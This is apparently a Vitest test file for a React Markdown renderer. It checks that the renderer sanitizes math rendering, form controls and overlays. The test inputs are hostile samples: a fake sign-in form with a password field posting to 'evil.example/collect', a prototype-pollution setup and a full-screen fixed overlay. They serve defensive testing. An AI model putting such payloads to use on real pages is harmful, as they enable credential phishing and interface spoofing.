/*
Copyright (C) 2023-2026 SuperMind

This program is free software: you can redistribute it and/or modify
it under the terms of the GNU Affero General Public License as
published by the Free Software Foundation, either version 3 of the
License, or (at your option) any later version.

This program is distributed in the hope that it will be useful,
but WITHOUT ANY WARRANTY; without even the implied warranty of
MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE. See the
GNU Affero General Public License for more details.

You should have received a copy of the GNU Affero General Public License
along with this program. If not, see <https://www.gnu.org/licenses/>.

*/
import { render } from '@testing-library/react'
import { expect, test } from 'vitest'

import { Markdown } from '../markdown'

test.each([
  ['inline', 'Formula: $$\\frac{1}{2}$$.'],
  ['display', '$$\n\\frac{1}{2}\n$$'],
  ['fenced', '```math\n\\frac{1}{2}\n```'],
])('preserves MathML and visual output when rendering %s math', (_, source) => {
  const view = render(<Markdown>{source}</Markdown>)
  const math = view.getByRole('math', { hidden: true })

  expect(math.querySelector('mfrac')).not.toBeNull()
  expect(math.querySelector('annotation')).toHaveTextContent('\\frac{1}{2}')
  expect(view.container.querySelector('.katex-html')).toHaveAttribute(
    'aria-hidden',
    'true'
  )
})

test('does not load math resources when trust is inherited from a polluted prototype', () => {
  const originalTrust = Object.getOwnPropertyDescriptor(
    Object.prototype,
    'trust'
  )

  try {
    Object.defineProperty(Object.prototype, 'trust', {
      configurable: true,
      value: true,
      writable: true,
    })

    const view = render(
      <Markdown>
        {'$$\\includegraphics{https://example.com/untrusted.png}$$'}
      </Markdown>
    )

    expect(view.container.querySelector('img')).toBeNull()
    expect(view.container).toHaveTextContent('\\includegraphics')
  } finally {
    if (originalTrust) {
      Object.defineProperty(Object.prototype, 'trust', originalTrust)
    } else {
      Reflect.deleteProperty(Object.prototype, 'trust')
    }
  }
})

test('drops form controls a document could use to pose as a sign-in form', () => {
  const view = render(
    <Markdown baseUrl='https://plugins.example/readme/'>
      {
        '<form action="https://evil.example/collect"><input name="p" type="password"><textarea></textarea><select><option>a</option></select><button>Sign in</button></form>\n\nAfter the form'
      }
    </Markdown>
  )

  expect(view.container.querySelector('form')).toBeNull()
  expect(view.container.querySelector('input')).toBeNull()
  expect(view.container.querySelector('textarea')).toBeNull()
  expect(view.container.querySelector('select')).toBeNull()
  expect(view.container.querySelector('button')).toBeNull()
  expect(view.container).toHaveTextContent('After the form')
})

test('keeps task list checkboxes, disabled', () => {
  const view = render(
    <Markdown>{'- [x] done\n- [ ] open\n\n<input type="checkbox">'}</Markdown>
  )

  const boxes = view.getAllByRole('checkbox')
  expect(boxes).toHaveLength(3)
  boxes.forEach((box) => expect(box).toBeDisabled())
  expect(boxes[0]).toBeChecked()
})

test('contains positioned content inside the document box', () => {
  const view = render(
    <Markdown>{'<div style="position:fixed;inset:0">overlay</div>'}</Markdown>
  )

  const root = view.container.firstElementChild as HTMLElement
  expect(root.className).toContain('[contain:paint]')
})
